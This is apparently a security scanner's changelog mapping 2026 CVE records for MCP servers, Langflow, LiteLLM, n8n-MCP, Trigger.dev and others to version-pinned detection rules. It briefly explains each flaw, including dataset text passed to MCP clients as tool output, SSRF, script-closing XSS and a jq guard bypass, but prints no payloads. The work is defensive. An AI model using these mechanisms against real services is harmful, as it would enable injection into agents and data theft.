**Five Linux kernel records whose patch text credits Anthropic or Claude Code.** `cgroup.kill`
missing the live threads of an exited thread-group leader (CVE-2026-100019), blk-iocost's donation
transfer dividing by zero (CVE-2026-99842) and its weights published in separate stores
(CVE-2026-139111), a power_supply reference leak in the AMD PMF driver (CVE-2026-142838) and a
use-after-free in virtio vsock after a failed restore (CVE-2026-143155). Each passed the watcher's
relevance check only on that credit, none carries a score, and nothing AAK reads states a kernel
version, as with the kernel record of the #1348 to #1352 section below.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-144950 | 5.5 | `mcp-proxy` (PyPI) | **New pin** `AAK-MCP-PROXY-CVE-2026-144950-001` (MEDIUM): 0.10.0 below 0.13.3, read in the wheels. A stated version required. | not filed |
| CVE-2026-142224 | 4.3 | `@bytebase/dbhub` (npm, image `bytebase/dbhub`) | **New pin** `AAK-MCP-DBHUB-CVE-2026-142224-001` (MEDIUM): 1.1.0 below 1.6.1, read in the tarballs, and the image's tags from 1.1.0 to 1.6.0. A stated version required. | not filed |
| CVE-2026-142227 | 4.2 | `deeptutor` (PyPI) | **New pin** `AAK-MCP-DEEPTUTOR-CVE-2026-142227-001` (MEDIUM): from 1.4.10 through 1.7.5, the newest, every wheel read; no fixed release, so an unversioned reference is reported. | not filed |
| CVE-2026-142158 | 4.2 | `@gomission/mcp` (npm) | **New pin** `AAK-MCP-MISSION-CVE-2026-142158-001` (MEDIUM): 0.2.0 below 0.2.2, read in the tarballs; 0.3.0-beta.1 reads as 0.3.0 and is left to the advisory feed. A stated version required. | not filed |
| CVE-2026-144962 | 7.2 | Nginx UI (`uozi/nginx-ui`) | **New image pin** `AAK-MCP-NGINXUI-CVE-2026-144962-001` (HIGH): tags from 2.4.1 below 2.9.2, read at the tags; the record names the MCP config tools as a way in. | #1355 |
| CVE-2026-141287 | 5.0 | Postiz (`ghcr.io/gitroomhq/postiz-app`) | The same image pin as CVE-2026-141281, `AAK-MCP-POSTIZ-CVE-2026-141281-001` (HIGH): tags from v1.65.1 below v2.26.1, the same fix, reported at the rule's HIGH. Tags v1.26.1 to v1.65.0, whose MCP tools set no post settings, are not reported. | not filed |
| CVE-2026-139902 | 3.1 | jpmorgan-payments/ai Documentation-Search MCP server | **Out of scope**, non-pinnable: a git commit range with no tag, release, package or image, and 0.0.1 in pyproject.toml either side of the fix. | not filed |
| CVE-2026-100019 | n/a | Linux kernel (`cgroup.kill`) | **Out of scope**, non-pinnable: matched on a credit line; nothing AAK reads states a kernel version. | not filed |
| CVE-2026-99842 | n/a | Linux kernel (blk-iocost donation) | **Out of scope**, non-pinnable: matched on a credit line; nothing AAK reads states a kernel version. | not filed |
| CVE-2026-139111 | n/a | Linux kernel (blk-iocost weights) | **Out of scope**, non-pinnable: matched on a credit line; nothing AAK reads states a kernel version. | not filed |
| CVE-2026-142838 | n/a | Linux kernel (AMD PMF power_supply) | **Out of scope**, non-pinnable: matched on a credit line; nothing AAK reads states a kernel version. | not filed |
| CVE-2026-143155 | n/a | Linux kernel (virtio vsock) | **Out of scope**, non-pinnable: matched on a credit line; nothing AAK reads states a kernel version. | not filed |

CVSS is the CNA's CVSS 3.1 score in NVD's record: VulnCheck's, and GAdvisory's for CVE-2026-141287;
the kernel records carry none.

## 2026-12-07 (v0.7.0): nine records the watcher held back, two since filed as #1356 and #1357, three CKAN MCP Server records joined to one rule, n8n-MCP and Trigger.dev CLI pins, three records left to the advisory feed and one out of scope, 2 new rules

The watcher held these nine back behind its caps; five were to be filed as `pin floor stale`. It
filed CVE-2026-76895 and CVE-2026-145674 as #1356 and #1357 on 7 Dec, before this section reached
main; the other seven stay unfiled. Each
is read here on 2026-12-07 against NVD's API record, saved unedited under tests/fixtures/nvd_cna,
the vendor's advisory and what ships: the CKAN MCP Server's, n8n-MCP's, Better Auth's and the
Trigger.dev CLI's npm tarballs, n8n-MCP's GHCR image tags, Trigger.dev's and LiteLLM's source at
their release tags, and OSV's records. OSV's current PyPI record of GHSA-hhww-mrg2-969h is saved
under tests/fixtures/cves/cve-2026-145674-litellm/osv. The three CKAN records join the CKAN rule
whose floor is their first published fix, n8n-MCP and the Trigger.dev CLI each get a pin of their
own beside a rule of a higher band, three records stay in the advisory feed with no floor moved,
and Trigger.dev's platform record has no artifact AAK reads. Each claim is measured in
tests/test_cve_batch_2026_12_07_floors.py, except what the bundled feed reports, which was measured
outside the suite.

### CVE-2026-76895 (#1356), CVE-2026-76896 and CVE-2026-76897 (not filed): joined to `AAK-MCP-CKAN-CVE-2026-73846-001` 2026-12-07

**The CKAN MCP Server's three MEDIUM records join `AAK-MCP-CKAN-CVE-2026-73846-001`, npm
`@aborruso/ckan-mcp-server` below 0.4.112, MEDIUM.** The vendor's advisories, each below 0.4.109:
GHSA-c499-9f77-93m8 (CVE-2026-76895), `ckan_package_show` and the other renderers put a dataset's
title, notes and resource fields into the tool result as the portal wrote them, so whoever
publishes a dataset writes text the MCP client reads as tool output (CVSS 3.1 6.9, CWE-74);
GHSA-3369-fmrv-vh4j (CVE-2026-76896), `ckan_list_resources`, with `check_source_portal` on by
default, sent requests to the scheme, host and port of a dataset's resource URLs, outside
`CKAN_ALLOWED_DOMAINS`, and told the caller which answered (CVSS 3.1 4.0, CWE-918); and
GHSA-v3j5-c4v8-4pjr (CVE-2026-76897), the HTTP transport's `/mcp` endpoint checked neither Origin
nor Host and listened on every interface, so a page the user opened could call its tools (CVSS 3.1
6.1, CWE-352).

Read in the npm tarballs: 0.3.1 and 0.4.108 put `notes` into the markdown verbatim and build
`StreamableHTTPServerTransport` with no `enableDnsRebindingProtection`, and `app.listen` takes no
host; `extractSourcePortal` and the probe are absent at 0.4.99 and present at 0.4.105, the first
npm release after the vendor's 0.4.104, with the probe on unless the caller turns it off; 0.4.112
fences portal text in an untrusted block (`wrapUntrusted`), makes the probe opt-in, and sets
`enableDnsRebindingProtection` with host and origin allow-lists on a 127.0.0.1 bind. The vendor's
log in the tarball fixes all three in v0.4.109, which npm and the git tags never got (they skip
from 0.4.108 to 0.4.112), so 0.4.112 is the first release that carries them. The log calls the
tool-output change containment, not a full fix, and at 0.4.112 and 0.4.147 (`latest`) the `json`
output mode still returns `notes` as the portal wrote it; the rule takes 0.4.112 as fixed, as the
advisory does, and its limitation says so.

`AAK-MCP-CKAN-CVE-2026-73846-001` already reports every release below 0.4.112, at MEDIUM, for flaws
the vendor fixed in v0.4.111 and v0.4.112, the same first published release, so a rule of its own
would report one dependency twice for one upgrade; the three records join it (title, description,
`cve_references` and limitations), as the #1351 record joined the CVE-2026-76812 rule. None names a lower bound and none is reported on fewer releases than its own: the CVE-2026-76896
probe ships from 0.4.105, and older releases are reported for the rule's other flaws. The records
name the GitHub project alone and OSV has no record of these advisories, so `aak update` adds
nothing for them.

### CVE-2026-144960 (not filed, `pin floor stale`): new pin 2026-12-07

**n8n-MCP gets `AAK-MCP-N8NMCP-CVE-2026-144960-001`: npm `n8n-mcp` below 2.98.1, and the images
`ghcr.io/czlonkowski/n8n-mcp` and `ghcr.io/czlonkowski/n8n-mcp-railway` at the same tags,
MEDIUM.** VulnCheck's record of GHSA-ppgm-m8rg-4wqv: the workflow diff engine behind
`n8n_update_partial_workflow` and the auto-fixer behind `n8n_autofix_workflow` used node names,
connection types and parameter paths as object keys unchecked, so a reserved key written by a
client, or in a workflow edited in n8n, wrote onto `Object.prototype`, which every tenant shares
in multi-tenant HTTP mode (CVSS 3.1 5.4, CWE-1321). The record names `pkg:npm/n8n-mcp` below 2.98.1
and the advisory 2.98.0 or earlier.

Read in the npm tarballs: 2.7.7, the first release, writes `workflow.connections[name][output]`
with no check; 2.98.0's diff engine refuses the reserved keys in a property path only, and its
auto-fixer checks none; 2.98.1 adds `utils/object-keys.js`, refuses reserved node names and
connection types in the diff engine and reserved path segments and connection keys in the
auto-fixer, and reads only own properties. GHCR tags both images 2.98.0 and 2.98.1 (image revisions 74fe603f and
79270197, the npm releases' commits); on 2026-12-07 `2.98` was the 2.98.1 digest and `latest` a
rebuild of 2.106.0's commit. `latest` on npm is 2.106.0, so a version must be stated.

The watcher titled it `pin floor stale` against `AAK-MCP-N8NMCP-CVE-2026-54052-001`, which reports
the tenant-backup flaws (CVE-2026-54052, CVE-2026-55608) below 2.57.4 at CRITICAL. Raising that
floor would report 2.57.4 to 2.98.0 as the critical flaw, so this record gets its own MEDIUM rule,
and the older rule keeps 2.57.4. OSV holds the CVE with git ranges alone, so `aak update` keeps NVD's
entry; where the pin reports the CVE, AAK-KNOWN-VULN-001 stands down on that line.

### CVE-2026-145065 (not filed, `pin floor stale`): new pin 2026-12-07

**The Trigger.dev CLI gets `AAK-MCP-TRIGGERDEV-CVE-2026-145065-001`: npm `trigger.dev` below 4.8.2,
MEDIUM.** VulnCheck's record of GHSA-38gm-2wgx-78rx: `writeAuthConfigFile` created the CLI's config
folder and the file holding its personal access token with no mode, so under a usual umask another
user on a shared host, CI runner or container could read the token (CVSS 3.1 5.5, CWE-256). The
record and the advisory name `trigger.dev` below 4.8.2 with no lower bound.

Read in the npm tarballs: 1.0.1 (January 2024), the first release with code, writes the token with
no mode, as 3.0.0, 4.0.0 and 4.8.1 do; 4.8.2 creates the folder 0700, writes a new 0600 file it
renames into place, and narrows the legacy `default.json`, each when it next writes. The MCP path
is the CLI's own: from 4.0.1 the stdio MCP server's sign-in (`mcpAuth`, `trigger.dev mcp`) writes
the token through the same function, absent at 4.0.0, and the `--mcp` dev server of 4.0.0 to 4.5.3
calls Trigger.dev with it. At the tags, v4.8.2's "fix(cli): maintain private config file
permissions" (12764a5a) is the change. `latest` is 4.9.3, so a version must be stated.

The watcher titled it `pin floor stale` against `AAK-MCP-TRIGGERDEV-CVE-2026-114090-001`, the HIGH
rule for the unauthenticated `--mcp` server from 4.0.0 below 4.5.4. That is another flaw in a
higher band, so its range stays, and this record gets its own rule over every release below 4.8.2,
the record's range. The rule's limitations say what that reports: releases before the MCP sign-in
(for `login` alone), the empty 2.3.18 placeholder, and `0.0.0-<name>-<date>` snapshots, including
ones cut after the fix. OSV holds the CVE with git ranges alone, so `aak update` keeps NVD's entry,
and AAK-KNOWN-VULN-001 stands down where the pin reports it.

### CVE-2026-145041 (not filed, `pin floor stale`): out of scope

**Trigger.dev's platform API, not the CLI the record names.** VulnCheck's record of
GHSA-99hv-gfpx-m2jj: a restricted API key triggered a task whose stored payload pointed at another
run's payload or output and then read it back through its own run (CVSS 3.1 5.3, CWE-639). The
advisory's package is "Trigger.dev Self-Hosted", below 4.8.2. Between the v4.8.1 and v4.8.2 tags
the fix is "fix(webapp): tighten ingestion credential checks" (79aae3be), which changes only
`apps/webapp` routes and services, the self-hosted server; npm's `trigger.dev` is the CLI, which
ships none of that code, and the server has no agent or MCP surface here. No pin names it, and the
CVE-2026-114090 range stays. VulnCheck's record names `pkg:npm/trigger.dev`, so AAK-KNOWN-VULN-001
reports the CLI below 4.8.2 at MEDIUM, after `aak update` and from the feed bundled with this
build, measured; that report follows the record's package, not a reading of the CLI.

### CVE-2026-141323 (not filed, `pin floor stale`): left to the advisory feed

**Better Auth's phone-number verification keys get no pin, and the 1.6.13 floor of
`AAK-MCP-BETTERAUTH-CVE-2026-53512-001` stays.** VulnCheck's record: the phone-number plugin stored
its codes in the shared verification table under the caller's `phoneNumber` itself, so a caller
who sent another flow's key as the number, a SIWE nonce key for one, verified that record with its
value, and could spend the attempts on a victim's sign-in code (CVSS 3.1 6.5, CWE-653). It names
`pkg:npm/better-auth` from 1.2.6-beta.8 below 1.7.16 and from 1.8.0-beta.0 below 1.8.0-beta.5,
and cites the hardening commit f25081ac and GHSA-q747-mqgr-4gh7, which VulnCheck's CVE-2026-134322
also cites for another phone-number flaw.

Read in the npm tarballs: 1.7.15 and 1.8.0-beta.4 pass `identifier: phoneNumber` when they store
a code; 1.7.16 and 1.8.0-beta.5 pass `phoneNumberOTPIdentifier(phoneNumber)`, the commit's
"phone-number-verification-namespace" change. The lower bound is the record's and was not read;
npm has no 1.2.6-beta.8, and 1.2.6-beta.11 is the first release inside it. The rule this was titled
against reports the OAuth provider an MCP server runs (`mcp`, `oidcProvider`,
`@better-auth/oauth-provider`), and this is the phone-number plugin, as the nine Better Auth records
of 2026-11-26 were, so the floor stays and no pin names it. OSV holds the CVE with git ranges alone,
so `aak update` keeps NVD's entry. Measured on the feed `aak update` would write:
AAK-KNOWN-VULN-001 reports 1.2.6-beta.11, 1.6.35, 1.7.15, 1.8.0-beta.0 and 1.8.0-beta.4 at MEDIUM
and stays quiet at 1.2.6-beta.7, 1.7.16, 1.7.29 (`latest`), 1.8.0-beta.5 and 1.8.0-beta.12. The
feed bundled with this build gives the same answers, measured outside the suite.

### CVE-2026-145674 (#1357): left to the advisory feed

**LiteLLM's SSO debug page gets no pin; AAK-KNOWN-VULN-001 reports it as GHSA-hhww-mrg2-969h.**
VulnCheck's record: the unauthenticated `/sso/debug/callback` route wrote identity-provider fields
into an inline script with `json.dumps`, which leaves `</script>` intact, so an IdP account whose
display name closed the script ran JavaScript in the proxy's origin when an admin opened the
callback URL (CVSS 3.1 6.8, CWE-79). It names `pkg:pypi/litellm` from 1.65.5 below 1.85.0, as
GitHub's reviewed advisory does.

Read at the tags: `proxy/management_endpoints/ui_sso.py` has no debug callback at v1.65.4-stable
and writes `json.dumps(filtered_result)` into the page at v1.65.5-nightly and v1.84.10; at
v1.85.0-rc.2 and v1.85.0 the payload's `</` becomes `<\/`. It is the proxy's admin UI, with no MCP
path, as the LiteLLM records of #1348 and #1350 were, so no pin names it. OSV's PyPI record of
GHSA-hhww-mrg2-969h lists the CVE as an alias, so `aak update` keeps it and drops NVD's entry as its
twin. Measured on that feed: AAK-KNOWN-VULN-001 reports a uv.lock on 1.65.5 and 1.84.10 at MEDIUM
as GHSA-hhww-mrg2-969h, with the CVE in the evidence, and not on 1.65.4, 1.85.0 or 1.112.2
(`latest`); 1.85.0rc2 sorts below 1.85.0 and is reported, though v1.85.0-rc.2 carries the fix. The
bundled feed gives the same answers, measured outside the suite.

### CVE-2026-145675 (not filed, `pin floor stale`): left to the advisory feed

**LiteLLM's `/key/info` check gets no pin, and `AAK-MCP-LITELLM-CVE-2026-136535-001` keeps its
1.104.0 floor.** VulnCheck's record of GHSA-4xm2-x5g5-wc8q: a virtual key with no user could read
the stored record of any other key with no user, other teams' keys included, because
`_can_user_query_key_info` compared the two keys' `user_id` values, both empty (CVSS 3.1 4.3,
CWE-639). It names `pkg:pypi/litellm` on four lines: below 1.106.12, 1.108.0 below 1.108.13,
1.109.0 below 1.109.3, and 1.110.0 below 1.110.2.

Read at the tags: `key_management_endpoints.py` adds the `key_info.user_id and` guard at v1.106.12,
v1.108.13, v1.109.3 and v1.110.2, and not at v1.104.0, v1.106.11, v1.108.12, v1.109.2 or v1.110.1;
v1.107.0-rc.4 lacks it too. The watcher titled the record against the stdio MCP rule, and this is
the proxy's key management, with no MCP path, so the floor stays, as it did for the #1350
record. OSV holds the CVE with git ranges alone, so `aak update` keeps
NVD's entry. Measured on that feed: AAK-KNOWN-VULN-001 reports 1.65.4, 1.104.0, 1.106.11, 1.108.12,
1.109.2, 1.110.0 and 1.110.1 at MEDIUM and not 1.106.12, 1.108.13, 1.109.3, 1.110.2 or 1.112.2.
PyPI's 1.107.0rc3 and 1.107.0rc4 fall between the record's lines and are not reported, though the
rc4 tag carries the flaw. The bundled feed gives the same answers, measured outside the suite.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-76895 | 6.9 | `@aborruso/ckan-mcp-server` (npm) | **Joins** `AAK-MCP-CKAN-CVE-2026-73846-001` (MEDIUM), no range change: every release up to 0.4.108, read in the tarballs; the advisory's fix, 0.4.109, was never published, so the floor is 0.4.112. | #1356 |
| CVE-2026-76896 | 4.0 | `@aborruso/ckan-mcp-server` (npm) | **Joins** `AAK-MCP-CKAN-CVE-2026-73846-001` (MEDIUM), no range change: the probe ships from 0.4.105, read in the tarballs; fixed in the unpublished 0.4.109, first released in 0.4.112. | not filed |
| CVE-2026-76897 | 6.1 | `@aborruso/ckan-mcp-server` (npm) | **Joins** `AAK-MCP-CKAN-CVE-2026-73846-001` (MEDIUM), no range change: every release up to 0.4.108, read in the tarballs; fixed in the unpublished 0.4.109, first released in 0.4.112. | not filed |
| CVE-2026-144960 | 5.4 | `n8n-mcp` (npm), `ghcr.io/czlonkowski/n8n-mcp` and `-railway` (images) | **New pin** `AAK-MCP-N8NMCP-CVE-2026-144960-001` (MEDIUM): every release up to 2.98.0, read in the tarballs; fixed in 2.98.1. A stated version required. The CVE-2026-54052 floor stays at 2.57.4. | not filed |
| CVE-2026-145065 | 5.5 | `trigger.dev` (npm) | **New pin** `AAK-MCP-TRIGGERDEV-CVE-2026-145065-001` (MEDIUM): every release up to 4.8.1, read in the tarballs; fixed in 4.8.2. A stated version required. The CVE-2026-114090 range stays. | not filed |
| CVE-2026-145041 | 5.3 | Trigger.dev self-hosted platform (`apps/webapp`) | **Out of scope**: the fix is in the self-hosted server, which no npm or PyPI package ships; AAK-KNOWN-VULN-001 reports npm `trigger.dev` below 4.8.2 at MEDIUM only because the record names it, measured. | not filed |
| CVE-2026-141323 | 6.5 | `better-auth` (npm) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports 1.2.6-beta.11 up to 1.7.15 and 1.8.0-beta.0 up to 1.8.0-beta.4 at MEDIUM, after `aak update` and from the feed bundled with this build, measured. No pin; the CVE-2026-53512 floor stays at 1.6.13. | not filed |
| CVE-2026-145674 | 6.8 | `litellm` (PyPI) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports 1.65.5 below 1.85.0 at MEDIUM as GHSA-hhww-mrg2-969h, after `aak update` and from the feed bundled with this build, measured. No pin. | #1357 |
| CVE-2026-145675 | 4.3 | `litellm` (PyPI) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports the record's four lines at MEDIUM from NVD's entry, after `aak update` and from the feed bundled with this build, measured; 1.107.0rc4 is not reported. No pin; the CVE-2026-136535 floor stays at 1.104.0. | not filed |

CVSS is the CNA's CVSS 3.1 score in NVD's record: GitHub's for the CKAN records and VulnCheck's for
the rest.

## 2026-12-07 (v0.7.0): 16 records the watcher held back, two since filed as #1353 and #1354, the last sixteen Langflow records of IBM's bulletin, three joined to rules of 2026-12-05, 3 new rules

NVD published these sixteen records of IBM bulletin 7297616 on 3 Dec, and the watcher held them
behind its cap (two dry runs of 7 Dec with the caps lifted agree). It filed CVE-2026-115549 and
CVE-2026-120078 as #1353 and #1354 on 7 Dec, before this section reached main, and none of the other
fourteen; with them all
twenty-nine records of the bulletin are ledgered. Each is read here on 2026-12-07 against NVD's API
record, its CVE record, the bulletin (fetched again, its change history still "20 Nov 2026:
Initial Publication", the same twenty-nine ids) and Langflow's source at its release tags, its
pull requests and its PyPI releases. NVD's records are saved unedited under tests/fixtures/nvd_cna.
GitHub's advisories for the sixteen are unreviewed and name no package, and OSV has none. IBM's
range is the same for each, Langflow OSS 1.0.0 through 1.13.0, fixed in 1.13.1, the release the
thirteen rules of 2026-12-03 to 2026-12-06 report. One fix, one row: a record joins the rule of the
bulletin whose flaw it shares, and the records whose flaw no rule names share one new rule per kind
of flaw, at the level of the highest of them, rather than sixteen more rules on one dependency line.
Each claim is measured in tests/test_cve_batch_2026_12_07_langflow.py.

### CVE-2026-120039, CVE-2026-120054 and CVE-2026-120073 (not filed): on the rules of 2026-12-05

**Three MEDIUM records join the HIGH rule of their flaw, and no range moves.** Each rule's title,
description, `cve_references` and limitation now name the second record, and the limitation says it
is reported at the rule's HIGH.

CVE-2026-120039 (CVSS 3.1 6.5, CWE-184): `scan_code_security()` did not check the callables a
decorator or a metaclass invokes, so a signed-in user ran denylisted operations and read files the
backend can. It joins `AAK-LANGFLOW-CVE-2026-120069-001`, the AST denylist rule, whose text already
counted "decorator and metaclass contexts" among the bulletin's AST records and 2d058f46 among the
denylist's commits. Read at the tags: 2d058f46 (Langflow PR 15943, "check implicit calls in
component definitions") applies the forbidden-reference checks to those calls in v1.13.1, and
v1.12.9 and v1.12.10 ship the same `code_security.py`; v1.13.0 does not have it. IBM names no
commit; the match is the record's wording.

CVE-2026-120054 (CVSS 3.1 6.3, CWE-78): the bulletin's normal-privilege twin of CVE-2026-120601,
which the 2026-12-05 text described without naming. It joins `AAK-LANGFLOW-CVE-2026-120601-001`.
Not traced: 0883e776, which re-checks an MCP stdio server's arguments, is still the only shipped
change between the v1.13.0 and v1.13.1 tags that touches how a process is started, and whether it
answers either record was not established.

CVE-2026-120073 (CVSS 3.1 5.4, CWE-639): a signed-in user created a flow with a predictable virtual
flow id and reached, and deleted, another user's information. It joins
`AAK-LANGFLOW-CVE-2026-127067-001`, the storage rule: both records are a caller-chosen flow id that
collides with a key another principal's data is kept under, and both fixes are in the same
validation, `_validate_new_flow_id`. A public flow keeps each visitor's history under a `uuid5` of
the visitor's id and the flow's, from 1.3.0 (`api/utils.py`; 1.2.0 has none). Read at the tags:
606c4e0b (Langflow PR 15876, "separate saved flows from public history identifiers") refuses to
create, import or delete a saved flow with such an id; GitHub's compare puts it in v1.12.7, v1.12.10
and v1.13.0 and not in v1.12.6, and `flows_helpers.py` has the check at v1.12.7, v1.12.8, v1.12.10
and v1.13.0 and not at v1.12.6. v1.13.1's 9567e202 adds the user-id check to the same validation.
By the code it is fixed from 1.12.7 and in 1.13.0; the rule follows IBM's range and says so. IBM
names no commit; the match is the record's wording.

### CVE-2026-115549 (#1353), CVE-2026-120079, CVE-2026-120598, CVE-2026-128879 and CVE-2026-120087 (not filed): new pin 2026-12-07

**`AAK-LANGFLOW-CVE-2026-115549-001` (HIGH): five disclosures of server secrets and files.** No
earlier rule of the bulletin is a disclosure, so the five share a new one, at the HIGH of
CVE-2026-115549.

CVE-2026-115549 (CVSS 3.1 7.5, no privileges, CWE-116): a remote attacker obtained sensitive
information through improper input validation. The record names no component, and the fix was not
traced.

CVE-2026-120079 (CVSS 3.1 6.5, CWE-201): an improper mask identifier in jq expressions disclosed
the server process environment. Read at the tags: the jq guard, `lfx/utils/jq_security.py`, is
absent at v1.12.2 and present from v1.12.3 (21fa1e5c, Langflow PR 15203, which refuses jq's
environment and input builtins before the Data Operations, JSON Operations and Parse JSON
components compile a program). It took a comma inside an `if` expression for an object-entry
separator and let the builtin name after it through as an object key until 5cba935a (Langflow PR
15782, "preserve jq conditional expressions during validation"), in v1.12.7; v1.12.7 and v1.13.0
ship the same file. By the code it is fixed from 1.12.7, and below 1.12.3 there is no guard at all.

CVE-2026-120598 (CVSS 3.1 6.5, CWE-209): a user allowed to create Knowledge Bases named any
environment variable and read its value in an error message. Read at the tags: the Knowledge Base
backends (`lfx/base/knowledge_bases/backends/`) are absent at v1.9.0 and present from v1.10.0, and
06e1b2c8 (Langflow PR 15783, "honor environment fallback and redact connection errors") stops them
resolving environment variables with `fallback_to_env_var` off and echoing resolved credentials in
OpenSearch errors; GitHub's compare puts it in v1.12.7, v1.12.10 and v1.13.0 and not in v1.12.6.
By the code it is fixed from 1.12.7.

CVE-2026-128879 (CVSS 3.1 5.5, CWE-532): log masking read named fields only, so an API key a client
sent in a query string reached the server and access logs in clear text. e810db60 (Langflow PR
16042, "redact credentials from query strings") is in v1.13.1, and the redactor's query-parameter
pattern is in `lfx/log/logger.py` at v1.12.9, v1.12.10 and v1.13.1 and not at v1.12.8 or v1.13.0.

CVE-2026-120087 (CVSS 3.1 4.3, CWE-22): a crafted URL request let a signed-in user traverse
directories and view files. The record names no component, and the fix was not traced: between the
tags 11a3b3e2 and 19f2b751 confine the Git and Oracle loaders' file reads, and v1.12.7 scopes the S3
uploader's local files (02bc50e4), but which of them, if any, answers the record was not
established.

The remediation adds rotating any API key a client sent in a query string while the logs were kept.

### CVE-2026-120038, CVE-2026-120083, CVE-2026-128866 and CVE-2026-128878 (not filed): new pin 2026-12-07

**`AAK-LANGFLOW-CVE-2026-120038-001` (MEDIUM): requests, and the server's OpenAI key, sent where a
signed-in user chose.** The bulletin's one earlier request forgery rule,
`AAK-MCP-LANGFLOW-CVE-2026-128877-001`, is the agentic MCP endpoint's Host header, traced to
86e36e80 and named for MCP; none of these four names an MCP surface, so they share a new rule
rather than join it. All four are MEDIUM.

CVE-2026-120038 (CVSS 3.1 6.5, CWE-863): the unified model-instantiation path bound no credential to
its endpoint, so a user named an OpenAI `base_url` and the server sent its OpenAI API key and model
requests there. Read at the tags: `get_llm` in `lfx/base/models/unified_models/instantiation.py`
(absent at v1.8.0, present from v1.9.0) checks an OpenAI key against its endpoint with
`ensure_credential_endpoint_allowed` from c6acf282 (Langflow PR 15944, "validate unified model
credential destinations"); the call is in v1.12.9, v1.12.10 and v1.13.1 and not in v1.12.8 or
v1.13.0. IBM names no commit; the match is the record's wording.

CVE-2026-120083 (CVSS 3.1 5.4), CVE-2026-128866 (CVSS 3.1 6.5) and CVE-2026-128878 (CVSS 3.1 6.4,
scope changed), each CWE-918: a signed-in user sent requests from the server, to map the network or
to obtain sensitive information. None names a component, and the fixes were not traced: between the
tags b02358d2 (Langflow PR 16041) checks MCP HTTP and SSE destinations and 46dc255a (Langflow PR
16043) the connection targets of six components, and v1.12.7 checks OpenSearch connector URLs
(d77ed0fb, Langflow PR 15756), but which change answers which record was not established.

### CVE-2026-120078 (#1354), CVE-2026-127061, CVE-2026-120071 and CVE-2026-120077 (not filed): new pin 2026-12-07

**`AAK-LANGFLOW-CVE-2026-120078-001` (HIGH): four authorization gaps.** The bulletin's earlier
authorization rules each name one surface (the public flow build, the A2A discovery endpoint, MCP
tool requests, the MCP tool listing and call); none of these four names one, so they share a new
rule, at the HIGH of CVE-2026-120078.

CVE-2026-120078 (CVSS 3.1 7.5, high attack complexity, CWE-639): improper enforcement of the
administrator-only code execution policy on stored workflow definitions let a signed-in user run
code. Not traced. The change closest to it is 4ca41fcd (Langflow PR 15781, "reconstruct workflow
status without component instantiation", in v1.12.7 and v1.13.0), after which reading a finished
workflow job no longer builds component source edited after the run; whether it answers the record
was not established, so the rule says neither that 1.12.7 is fixed nor that it is not.

CVE-2026-127061 (CVSS 3.1 6.5, CWE-639), a broken object-level authorization check that disclosed
sensitive information, CVE-2026-120071 (CVSS 3.1 5.4, CWE-284), improper access control that
disclosed information and denied service, and CVE-2026-120077 (CVSS 3.1 4.2, CWE-284), improper
access control that bypassed security restrictions: none names a component, and none was traced.

### What the rules report

Measured with the scanner: `langflow==1.13.0` in a requirements file fires each of the three new
rules once, on line 1, and `langflow==1.13.1` fires none of them (fixture pairs under
tests/fixtures/cves); the three joined rules fire as they did. Every release from 1.0.0 below
1.13.0 now fires seventeen Langflow rules and 1.13.0 sixteen. The advisory feed bundled on
2026-12-06 already holds the sixteen records, mapped to PyPI `langflow` by the package map's
Langflow OSS row, so before this section AAK-KNOWN-VULN-001 reported each on 1.0.0 to 1.13.0 at
its own level (HIGH for CVE-2026-115549 and CVE-2026-120078, MEDIUM for the rest). With the rules
naming them it stands down on each line they report, measured with an empty home on 1.0.0, 1.12.10
and 1.13.0: sixteen of its findings on 1.13.0 before, none after. The suite reads the frozen 0.6.39
bundle, which lacks them, so its tests measure the same after `aak update`. Each rule takes IBM's
range, so 1.12.9 and 1.12.10, cut from the 1.12 branch with most of the 1.13.1 fixes backported,
are reported; where the code says a record is fixed earlier, the rule's limitation says so. A
1.13.0 pre-release reads as 1.13.0 and is reported; a 1.13.1 release candidate reads as 1.13.1 and
is not. `latest` was 1.13.5 on 2026-12-07, with 1.14.0rc0 the newest pre-release, so the rows need
a stated version, as the 1.13.1 rows before them do. No record names `langflow-base` or `lfx`, and
the `langflowai/langflow` image is not read.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-120039 | 6.5 | `langflow` (PyPI) | **Joins** `AAK-LANGFLOW-CVE-2026-120069-001` (HIGH), no range change: the decorator and metaclass calls the AST denylist missed; fixed in 1.13.1 (2d058f46, read at the tags, matched by wording) and backported to 1.12.9. A stated version required. Not an MCP surface. | not filed |
| CVE-2026-120054 | 6.3 | `langflow` (PyPI) | **Joins** `AAK-LANGFLOW-CVE-2026-120601-001` (HIGH), no range change: the normal-privilege twin of CVE-2026-120601; not traced to a commit; fixed in 1.13.1. A stated version required. | not filed |
| CVE-2026-120073 | 5.4 | `langflow` (PyPI) | **Joins** `AAK-LANGFLOW-CVE-2026-127067-001` (HIGH), no range change: a flow created at another user's virtual flow id; by the code fixed from 1.12.7 (606c4e0b) and in 1.13.0, which the limitation states. A stated version required. | not filed |
| CVE-2026-115549 | 7.5 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-115549-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range; an unauthenticated disclosure, not traced to a commit; fixed in 1.13.1. A stated version required. | #1353 |
| CVE-2026-120079 | 6.5 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-115549-001` (HIGH): the jq guard read a builtin after a comma in an `if` as an object key; by the code fixed from 1.12.7 (5cba935a) and in 1.13.0, no guard below 1.12.3. | not filed |
| CVE-2026-120598 | 6.5 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-115549-001` (HIGH): Knowledge Base errors gave environment values back; by the code fixed from 1.12.7 (06e1b2c8) and in 1.13.0; backends from 1.10.0. | not filed |
| CVE-2026-128879 | 5.5 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-115549-001` (HIGH): API keys in query strings logged in clear; fixed in 1.13.1 (e810db60) and backported to 1.12.9. | not filed |
| CVE-2026-120087 | 4.3 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-115549-001` (HIGH): a path traversal by URL request, not traced to a commit; fixed in 1.13.1. | not filed |
